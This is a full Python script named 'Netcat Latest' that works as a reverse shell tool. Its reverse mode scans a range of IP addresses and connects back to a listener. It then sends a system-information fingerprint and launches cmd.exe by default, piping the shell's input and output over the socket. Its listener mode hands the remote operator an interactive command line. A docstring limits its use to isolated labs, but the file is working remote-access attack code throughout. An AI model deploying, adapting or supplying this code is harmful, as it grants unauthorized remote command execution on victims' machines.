#!/usr/bin/env python3
"""
Netcat Latest (verbose + trace + optional metrics)

Enhancements over previous:
 - --trace: extremely verbose per-chunk timing/RTT/throughput/hex previews
 - --metrics: periodic CPU/RAM usage reporting per session (uses psutil if available)
 - Per-session rotating file logs when --log-file provided
 - Connection lifecycle logs (connect/close/start/exit)
 - Socket local/peer reporting
 - Periodic session status reporter thread (can be disabled)
 - Robust exception handling and session summary
 - Backwards-compatible CLI
Security: Run only in an isolated lab/VM you control. This tool can spawn local shells
         (execute argument) and open network sockets.
"""

import os
import shutil
import socket
import subprocess
import time
import threading
import argparse
import sys
import hashlib
import logging
from logging.handlers import RotatingFileHandler
from datetime import datetime

# New imports
import random
import signal
import platform
import traceback

# Attempt to import psutil for metrics; optional
try:
    import psutil
    PSUTIL_AVAILABLE = True
except Exception:
    PSUTIL_AVAILABLE = False

# -----------------------
# Global shutdown flag
# -----------------------
_shutdown = False

# -----------------------
# Helpers: pseudotags, hexdump, logger setup
# -----------------------
def memory_address_tag():
    """Generate pseudo memory address hex tag for debug/log context"""
    return f"0x{random.randint(0x100000, 0xFFFFFF):06X}"

def pseudo_mem_tag():
    """Generate short pseudo memory tag for logs when real addresses unavailable."""
    return memory_address_tag()

def hexdump(data, length=256):
    if not data:
        return "<empty>"
    try:
        if isinstance(data, str):
            bs = data.encode('latin-1', errors='replace')
        else:
            bs = data
    except Exception:
        bs = repr(data).encode('latin-1', errors='replace')

    out_lines = []
    slice_len = min(len(bs), length)
    for i in range(0, slice_len, 16):
        chunk = bs[i:i+16]
        hexpart = " ".join("{:02x}".format(b if isinstance(b, int) else ord(b)) for b in chunk)
        try:
            asc = "".join((chr(b) if 32 <= b < 127 else ".") for b in chunk)
        except Exception:
            asc = "".join((c if 32 <= ord(c) < 127 else ".") for c in chunk)
        out_lines.append("{:04x}  {:48}  {}".format(i, hexpart.ljust(48), asc))
    if len(bs) > length:
        out_lines.append("... (total {} bytes)".format(len(bs)))
    return "\n".join(out_lines)

def make_base_logger(verbose=False):
    """Return base logger (root-like) configured for console output."""
    logger = logging.getLogger("netcat_v3")
    # Reset handlers to avoid duplicates on repeated imports
    if logger.handlers:
        logger.handlers = []
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)

    th = logging.StreamHandler()
    th.setLevel(logging.DEBUG if verbose else logging.INFO)
    tfmt = logging.Formatter("%(asctime)s [%(levelname)s] %(message)s", "%H:%M:%S")
    th.setFormatter(tfmt)
    logger.addHandler(th)
    return logger

def make_session_logger(session_id: int, base_log_file: str = None):
    """
    Create a per-session logger. If base_log_file provided, create rotating handler
    with filename pattern <base>-session-<id>.log
    """
    name = f"netcat_v3.session.{session_id}"
    logger = logging.getLogger(name)
    # Clear existing handlers for idempotence
    if logger.handlers:
        logger.handlers = []
    logger.setLevel(logging.DEBUG)

    # Console handler (DEBUG)
    ch = logging.StreamHandler()
    ch.setLevel(logging.DEBUG)
    fmt = logging.Formatter("%(asctime)s [%(levelname)s] [#%(session_id)d] %(message)s", "%H:%M:%S")
    # Use a wrapper to inject session_id into records
    class SessionFilter(logging.Filter):
        def filter(self, record):
            setattr(record, "session_id", session_id)
            return True
    ch.setFormatter(fmt)
    ch.addFilter(SessionFilter())
    logger.addHandler(ch)

    # File handler (optional)
    if base_log_file:
        # build per-session filename
        base, ext = os.path.splitext(base_log_file)
        filename = f"{base}-session-{session_id}{ext or '.log'}"
        fh = RotatingFileHandler(filename, maxBytes=4_000_000, backupCount=3)
        fh.setLevel(logging.DEBUG)
        ffmt = logging.Formatter("%(asctime)s [%(levelname)s] %(name)s %(funcName)s:%(lineno)d - %(message)s", "%Y-%m-%d %H:%M:%S")
        fh.setFormatter(ffmt)
        logger.addHandler(fh)
        logger.debug("Per-session file logging enabled: %s", filename)

    return logger

# -----------------------
# Process memory map dumper (best-effort)
# -----------------------
def dump_process_memory_map(pid, logger=None, max_lines=100):
    """
    Best-effort display of a process' memory mapping / address ranges.
    - On Linux: reads /proc/<pid>/maps and prints parsed ranges (ADDR_START-ADDR_END perms offset dev inode pathname)
    - On Windows: attempts psutil.Process(pid).memory_maps() (fields vary by platform)
    - On other/os failure: returns a pseudo memory tag and an informative message.

    Returns: list of strings (each line) so caller can log or print.
    """
    lines = []
    try:
        system = platform.system().lower()
        if system == "linux":
            maps_path = f"/proc/{pid}/maps"
            try:
                with open(maps_path, "r", encoding="utf-8", errors="replace") as f:
                    for i, raw in enumerate(f):
                        if i >= max_lines:
                            lines.append(f"... (truncated after {max_lines} lines)")
                            break
                        raw = raw.strip()
                        lines.append(raw)
                if not lines:
                    lines.append(f"[info] /proc/{pid}/maps empty or inaccessible.")
                return lines
            except FileNotFoundError:
                lines.append(f"[error] /proc/{pid}/maps not found (pid {pid} may not exist).")
                return lines
            except PermissionError:
                lines.append(f"[error] Permission denied reading /proc/{pid}/maps. Try running as root.")
                return lines
            except Exception as e:
                lines.append(f"[error] Failed to read /proc/{pid}/maps: {e}")
                lines.append(traceback.format_exc())
                return lines

        elif system == "windows":
            # psutil may expose memory maps, but fields vary; present best-effort view
            if PSUTIL_AVAILABLE:
                try:
                    proc = psutil.Process(pid)
                    mmaps = proc.memory_maps()
                    if not mmaps:
                        lines.append(f"[info] psutil.memory_maps() returned empty for pid {pid}.")
                    else:
                        for i, m in enumerate(mmaps):
                            if i >= max_lines:
                                lines.append(f"... (truncated after {max_lines} entries)")
                                break
                            try:
                                addr = getattr(m, "addr", None)
                                if not addr and hasattr(m, "addr_start") and hasattr(m, "addr_end"):
                                    addr = f"{hex(m.addr_start)}-{hex(m.addr_end)}"
                                path = getattr(m, "path", "<anonymous>")
                                rss = getattr(m, "rss", getattr(m, "size", "N/A"))
                                lines.append(f"{addr or pseudo_mem_tag()}  rss={rss}  path={path}")
                            except Exception:
                                lines.append(repr(m))
                    return lines
                except psutil.NoSuchProcess:
                    lines.append(f"[error] No such process: pid {pid}")
                    return lines
                except Exception as e:
                    lines.append(f"[error] psutil raised: {e}")
                    lines.append(traceback.format_exc())
                    return lines
            else:
                lines.append("[error] psutil not available on Windows. Install psutil for memory map info.")
                lines.append(f"[fallback] pseudo address: {pseudo_mem_tag()}")
                return lines

        else:
            # other OS: try psutil generic fallback
            if PSUTIL_AVAILABLE:
                try:
                    proc = psutil.Process(pid)
                    try:
                        mmaps = proc.memory_maps()
                        if mmaps:
                            for i, m in enumerate(mmaps):
                                if i >= max_lines:
                                    lines.append(f"... (truncated after {max_lines} entries)")
                                    break
                                lines.append(repr(m))
                        else:
                            lines.append(f"[info] memory_maps() empty for pid {pid}")
                        return lines
                    except Exception as e:
                        lines.append(f"[error] psutil.memory_maps() failed: {e}")
                        lines.append(traceback.format_exc())
                        return lines
                except Exception as e:
                    lines.append(f"[error] psutil.Process({pid}) failed: {e}")
                    lines.append(traceback.format_exc())
                    return lines
            else:
                lines.append(f"[info] Platform '{platform.system()}' not explicitly supported. Using pseudo tag.")
                lines.append(f"[fallback] pseudo address: {pseudo_mem_tag()}")
                return lines

    except Exception as e:
        lines.append(f"[fatal] Unexpected error in dump_process_memory_map: {e}")
        lines.append(traceback.format_exc())
        return lines

# -----------------------
# Session counter
# -----------------------
_session_counter = 0
_session_lock = threading.Lock()
def next_session_id():
    global _session_counter
    with _session_lock:
        _session_counter += 1
        return _session_counter

# -----------------------
# Session status reporter (periodic) -- kept but can be disabled
# -----------------------
def start_status_reporter(logger, session_info, interval=5.0, enable_metrics=False):
    """
    Start a daemon thread that logs periodic session stats.
    session_info is a dict updated by s2p/p2s functions.
    NOTE: This reporter may be disabled by not calling this function.
    """
    def reporter():
        proc = psutil.Process(os.getpid()) if enable_metrics and PSUTIL_AVAILABLE else None
        while not session_info.get("_stop", False) and not globals().get("_shutdown", False):
            try:
                duration = time.time() - session_info.get('start', time.time())
                in_b = session_info.get('bytes_in', 0)
                out_b = session_info.get('bytes_out', 0)
                if enable_metrics and PSUTIL_AVAILABLE and proc:
                    cpu = proc.cpu_percent(interval=0.1)
                    mem = proc.memory_info().rss / 1024.0 / 1024.0
                    logger.info("Live stats: %.1fs elapsed | in=%d bytes | out=%d bytes | CPU=%.1f%% | RAM=%.2fMB",
                                duration, in_b, out_b, cpu, mem)
                else:
                    logger.info("Live stats: %.1fs elapsed | in=%d bytes | out=%d bytes",
                                duration, in_b, out_b)
            except Exception as e:
                logger.debug("Status reporter error: %s", e)
            # sleep with early exit checks in small increments
            for _ in range(int(interval*10)):
                if session_info.get("_stop", False) or globals().get("_shutdown", False):
                    return
                time.sleep(0.1)
    t = threading.Thread(target=reporter, name=f"session-reporter-{session_info.get('id')}", daemon=True)
    t.start()
    return t

# -----------------------
# Signal handlers / graceful shutdown
# -----------------------
def setup_signal_handlers(logger=None):
    """Handle Ctrl+C gracefully for Windows/Linux"""
    def handle_sigint(sig, frame):
        global _shutdown
        _shutdown = True
        tag = memory_address_tag()
        msg = f"[!] KeyboardInterrupt received (signal={sig}) at {tag}. Shutting down cleanly..."
        if logger:
            logger.warning(msg)
        else:
            print(msg)
        # short grace to let threads notice flag
        try:
            time.sleep(0.3)
        except Exception:
            pass
        # force exit
        try:
            sys.exit(0)
        except SystemExit:
            os._exit(0)

    try:
        signal.signal(signal.SIGINT, handle_sigint)
        # SIGTERM may not be available on some platforms (Windows), but try anyway.
        try:
            signal.signal(signal.SIGTERM, handle_sigint)
        except Exception:
            pass
    except Exception as e:
        if logger:
            logger.error("Failed to setup signal handlers: %s", e)

# -----------------------
# Core IO: s2p / p2s with enhanced logging + shutdown checks
# -----------------------
def p2s(s, p, logger, hexdump_enabled=False, chunk_size=1024, hexdump_length=256, session_info=None, trace=False):
    """Read from process stdout in chunks -> send to socket; log one entry per chunk."""
    try:
        while not globals().get("_shutdown", False) and not (session_info and session_info.get("_stop", False)):
            out = p.stdout.read(chunk_size)
            if not out:
                logger.debug("p2s: process stdout closed or EOF")
                break

            send_start = time.perf_counter()
            try:
                s.sendall(out)
            except Exception as e:
                tag = memory_address_tag()
                logger.debug("p2s: socket sendall failed at %s: %s", tag, e)
                break
            send_elapsed = time.perf_counter() - send_start

            if session_info is not None:
                session_info['bytes_out'] = session_info.get('bytes_out', 0) + len(out)

            if hexdump_enabled and logger.isEnabledFor(logging.DEBUG):
                elapsed = send_elapsed if send_elapsed > 0 else 1e-6
                kb_per_s = (len(out) / 1024.0) / elapsed
                sha = hashlib.sha256(out).hexdigest()[:16]
                logger.debug("[OUT] Sent %d bytes in %.6fs (%.2f KB/s) SHA256=%s", len(out), elapsed, kb_per_s, sha)
                try:
                    logger.debug("hexdump preview:\n%s", hexdump(out, length=hexdump_length))
                except Exception:
                    pass
                if trace:
                    try:
                        txt = out.decode('utf-8', errors='replace')
                        logger.debug("text preview (out):\n%s", txt)
                    except Exception:
                        pass
    except Exception as e:
        tag = memory_address_tag()
        logger.exception("p2s: unexpected exception at %s: %s", tag, e)

def s2p(s, p, logger, hexdump_enabled=False, chunk_size=1024, hexdump_length=256, session_info=None, trace=False):
    """Read from socket in chunks -> write to process.stdin; log per chunk if enabled."""
    try:
        while not globals().get("_shutdown", False) and not (session_info and session_info.get("_stop", False)):
            recv_start = time.perf_counter()
            try:
                data = s.recv(chunk_size)
            except socket.timeout:
                if globals().get("_shutdown", False):
                    break
                continue
            except Exception as e:
                tag = memory_address_tag()
                logger.debug("s2p recv exception at %s: %s", tag, e)
                break
            recv_elapsed = time.perf_counter() - recv_start

            if not data:
                logger.debug("s2p: remote closed connection (empty recv)")
                break

            if session_info is not None:
                session_info['bytes_in'] = session_info.get('bytes_in', 0) + len(data)

            if hexdump_enabled and logger.isEnabledFor(logging.DEBUG):
                sha = hashlib.sha256(data).hexdigest()[:16]
                kb_per_s = (len(data) / 1024.0) / (recv_elapsed if recv_elapsed > 0 else 1e-6)
                logger.debug("[IN ] Recv %d bytes in %.6fs (%.2f KB/s) SHA256=%s", len(data), recv_elapsed, kb_per_s, sha)
                try:
                    logger.debug("hexdump preview:\n%s", hexdump(data, length=hexdump_length))
                except Exception:
                    pass
                if trace:
                    try:
                        txt = data.decode('utf-8', errors='replace')
                        logger.debug("text preview (in):\n%s", txt)
                    except Exception:
                        pass

            try:
                p.stdin.write(data)
                p.stdin.flush()
            except Exception as e:
                tag = memory_address_tag()
                logger.debug("s2p: write to process stdin failed at %s: %s", tag, e)
                break
    except Exception as e:
        tag = memory_address_tag()
        logger.exception("s2p: unexpected exception at %s: %s", tag, e)

# -----------------------
# Listener-side helpers (server) - no hexdump when printing output
# -----------------------
def receiver(conn):
    while not globals().get("_shutdown", False):
        try:
            data = conn.recv(4096)
            if not data:
                print("[!] Connection closed by remote")
                conn.close()
                os._exit(0)
            try:
                text = data.decode('utf-8', errors='replace')
            except Exception:
                text = repr(data)
            print(text, end="", flush=True)
        except Exception:
            print("[!] Server/socket must have died...time to hop off")
            try:
                conn.close()
            except:
                pass
            os._exit(0)

def sender(conn):
    while not globals().get("_shutdown", False):
        try:
            mycmd = input("")
        except EOFError:
            print("[*] Input closed, exiting sender")
            try: conn.close()
            except: pass
            os._exit(0)
        mycmd = mycmd + "\n"
        try:
            conn.send(mycmd.encode())
        except Exception:
            print("[!] Server/socket must have died...time to hop off")
            try: conn.close()
            except:
                pass
            os._exit(0)

# -----------------------
# Reverse (client) mode with enhanced logging
# -----------------------
def reverse_tcp_windows(ip_range_start, ip_range_end, port, base_ip, execute,
                        chunk_size=1024, hexdump_length=256, verbose=False, log_file=None,
                        trace=False, metrics=False):
    base_logger = make_base_logger(verbose or trace)
    hexdump_enabled = True  # client-side we keep hexdump in debug modes

    while not globals().get("_shutdown", False):
        for i in range(int(ip_range_start), int(ip_range_end) + 1):
            ip = f'{base_ip}.{i}'
            try:
                base_logger.info("Attempting connect to %s:%d", ip, port)
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                # small timeout for connect attempts
                s.settimeout(3.0)
                try:
                    s.connect((ip, port))
                except Exception as e:
                    base_logger.debug("Connection attempt to %s failed: %s", ip, e)
                    s.close()
                    continue

                # Try to send SYSINFO handshake (best-effort)
                try:
                    import platform as _platform
                    sys_name = _platform.system()
                    sys_release = _platform.release()
                    sys_version = _platform.version()
                    arch = _platform.machine()
                    sysinfo = f"SYSINFO:{sys_name} {sys_release} build {sys_version} ({arch})\n"
                    s.sendall(sysinfo.encode('utf-8', errors='replace'))
                    base_logger.debug("SYSINFO sent for %s: %s", ip, sysinfo.strip())
                except Exception as e:
                    base_logger.debug("SYSINFO send failed: %s", e)

                # After connect, move socket to blocking mode and possibly larger recv timeout
                try:
                    s.settimeout(None)
                except Exception:
                    pass

                # Good: connected
                session_id = next_session_id()
                session_info = {'id': session_id, 'bytes_in':0, 'bytes_out':0, 'start':time.time(), '_stop':False}
                sess_logger = make_session_logger(session_id, base_log_file=log_file)
                sess_logger.info("========== [SESSION START #%d - %s:%d at %s] ==========",
                                 session_id, ip, port, datetime.now().strftime("%Y-%m-%d %H:%M:%S"))

                # log socket details
                try:
                    local = s.getsockname()
                    peer = s.getpeername()
                    sess_logger.debug("Socket local=%s:%d peer=%s:%d", local[0], local[1], peer[0], peer[1])
                except Exception as e:
                    sess_logger.debug("Could not get socket names: %s", e)

                # find executable
                execute_path = shutil.which(execute)
                if not execute_path:
                    sess_logger.warning("Executable %s not found in PATH. Closing socket.", execute)
                    try: s.close()
                    except: pass
                    continue

                sess_logger.debug("Spawning process: %s", execute_path)
                try:
                    x = subprocess.Popen([execute_path],
                                         stdout=subprocess.PIPE,
                                         stderr=subprocess.STDOUT,
                                         stdin=subprocess.PIPE,
                                         bufsize=0)
                except Exception as e:
                    sess_logger.exception("Failed to spawn process %s: %s", execute_path, e)
                    try: s.close()
                    except: pass
                    continue

                # Status reporter disabled per user request (no periodic live stats)
                reporter_thread = None
                # if you want to re-enable: call start_status_reporter(sess_logger, session_info, interval=5.0, enable_metrics=metrics)

                # Log memory maps for the current process and child process (best-effort)
                try:
                    for pid in (os.getpid(), getattr(x, "pid", None)):
                        if pid is None:
                            continue
                        mem_lines = dump_process_memory_map(pid, sess_logger, max_lines=20)
                        for L in mem_lines:
                            sess_logger.debug("[MEMMAP pid=%d] %s", pid, L)
                except Exception as e:
                    sess_logger.debug("Failed dump_process_memory_map for pid=%s: %s", getattr(x, "pid", None), e)

                # start IO threads
                t_s2p = threading.Thread(target=s2p, args=(s, x, sess_logger, hexdump_enabled, chunk_size, hexdump_length, session_info, trace), name=f"s2p-{session_id}", daemon=True)
                t_p2s = threading.Thread(target=p2s, args=(s, x, sess_logger, hexdump_enabled, chunk_size, hexdump_length, session_info, trace), name=f"p2s-{session_id}", daemon=True)
                t_s2p.start()
                t_p2s.start()
                sess_logger.info("IO threads started: s2p=%s p2s=%s", t_s2p.name, t_p2s.name)

                # Wait for process exit, but keep threads running until they notice socket/process closed
                try:
                    ret = x.wait()
                    sess_logger.info("Process exited with return code %s", ret)
                except Exception as e:
                    sess_logger.exception("Error waiting for process: %s", e)
                finally:
                    # mark reporter stop and give it a moment
                    session_info['_stop'] = True
                    # short grace to flush
                    time.sleep(0.2)
                    duration = time.time() - session_info.get('start', time.time())
                    sess_logger.info("========== [SESSION END #%d at %s] ==========",
                                     session_id, datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
                    sess_logger.info("Session summary: duration=%.2fs | bytes_in=%d | bytes_out=%d",
                                     duration, session_info.get('bytes_in',0), session_info.get('bytes_out',0))
                    try:
                        s.close()
                    except:
                        pass
                    # remove session logger handlers to release file handles
                    handlers = list(sess_logger.handlers)
                    for h in handlers:
                        try:
                            h.flush()
                            h.close()
                        except:
                            pass
                        try:
                            sess_logger.removeHandler(h)
                        except:
                            pass

            except Exception as e:
                base_logger.exception("Unexpected error while attempting connection to %s: %s", ip, e)
                # small sleep to avoid tight loop on unexpected errors
                time.sleep(1)

# -----------------------
# Listener (server) mode with SYSINFO read-once before starting interactive loop
# -----------------------
def listener_mode(bind_ip, bind_port, verbose=False, log_file=None, trace=False, metrics=False):
    base_logger = make_base_logger(verbose or trace)
    host = bind_ip
    port = bind_port

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((host, port))
    s.listen(5)
    print(f"[*] Listening on {host}:{port}")

    conn, addr = s.accept()
    print(f"[*] Accepted new connection from: {addr[0]}:{addr[1]}")
    print(f"[*] Opened shell target -> {addr[0]}:{addr[1]}")

    # Try to read a short SYSINFO handshake sent by client (non-blocking small timeout)
    initial_buffer = b''
    try:
        conn.settimeout(1.5)   # short window to receive sysinfo
        initial_buffer = conn.recv(4096)
    except socket.timeout:
        initial_buffer = b''
    except Exception:
        initial_buffer = b''
    finally:
        try:
            conn.settimeout(None)
        except:
            pass

    if initial_buffer:
        try:
            text_buf = initial_buffer.decode('utf-8', errors='replace')
            if text_buf.startswith("SYSINFO:"):
                first_line = text_buf.splitlines()[0]
                sysinfo_payload = first_line[len("SYSINFO:"):].strip()
                print(f"[*] System target information: {sysinfo_payload}\n")
                rest = "\n".join(text_buf.splitlines()[1:]).encode('utf-8', errors='replace')
            else:
                rest = initial_buffer
        except Exception:
            rest = initial_buffer
    else:
        rest = b''

    # start receiver that will first print any buffered data (if present), then continue normal recv loop
    def receiver_inject(conn, rest_bytes):
        try:
            if rest_bytes:
                print(rest_bytes.decode('utf-8', errors='replace'), end='', flush=True)
        except:
            pass
        receiver(conn)

    if rest:
        threading.Thread(target=receiver_inject, args=(conn, rest), daemon=True).start()
    else:
        threading.Thread(target=receiver, args=(conn,), daemon=True).start()

    threading.Thread(target=sender, args=(conn,), daemon=True).start()

    try:
        while not globals().get("_shutdown", False):
            time.sleep(1)
    except KeyboardInterrupt:
        base_logger.info("KeyboardInterrupt received: shutting down listener")
        try:
            conn.close()
        except:
            pass
        try:
            s.close()
        except:
            pass
        sys.exit()

# -----------------------
# Main
# -----------------------
def parse_args():
    p = argparse.ArgumentParser(description="Netcat Listener + Reverse TCP (Verbose + SYSINFO + Trace/Metrics)")
    p.add_argument("-i", "--ip", type=str, default="0.0.0.0", help="IP address to bind (default: 0.0.0.0)")
    p.add_argument("-p", "--port", type=int, required=True, help="Port number")
    p.add_argument("--reverse", "-r", action="store_true", help="Enable reverse TCP mode (client)")
    p.add_argument("--ip-range-start", type=int, help="Start of IP range for reverse TCP")
    p.add_argument("--ip-range-end", type=int, help="End of IP range for reverse TCP")
    p.add_argument("--base-ip", type=str, default="192.168.18", help="Base IP for reverse TCP (default: 192.168.18)")
    p.add_argument("-e", "--execute", type=str, default="cmd.exe", help="Executable to run (default: cmd.exe)")
    p.add_argument("--chunk-size", type=int, default=1024, help="Chunk size for reading process stdout (default: 1024)")
    p.add_argument("--hexdump-length", type=int, default=256, help="Number of bytes to show in hexdump preview (default: 256)")
    p.add_argument("--trace", action="store_true", help="Enable extreme trace logging (per-chunk hexdumps & text previews)")
    p.add_argument("--metrics", action="store_true", help="Enable periodic system metrics (uses psutil if available)")
    p.add_argument("--verbose", "-v", action="store_true", help="Enable verbose debug output (client-side hexdump)")
    p.add_argument("--log-file", help="Optional base path for per-session log files (e.g. netcat.log)")
    return p.parse_args()

def main():
    args = parse_args()

    if args.metrics and not PSUTIL_AVAILABLE:
        print("[!] psutil not available: --metrics will run without system metrics (install psutil to enable).")

    base_logger = make_base_logger(args.verbose or args.trace)
    setup_signal_handlers(base_logger)

    if args.reverse:
        if args.ip_range_start is None or args.ip_range_end is None:
            print("[!] Reverse mode requires --ip-range-start and --ip-range-end")
            sys.exit(1)
        reverse_tcp_windows(args.ip_range_start, args.ip_range_end, args.port, args.base_ip, args.execute,
                            chunk_size=args.chunk_size, hexdump_length=args.hexdump_length,
                            verbose=args.verbose, log_file=args.log_file, trace=args.trace, metrics=args.metrics)
    else:
        listener_mode(args.ip, args.port, verbose=args.verbose, log_file=args.log_file, trace=args.trace, metrics=args.metrics)

if __name__ == "__main__":
    main()
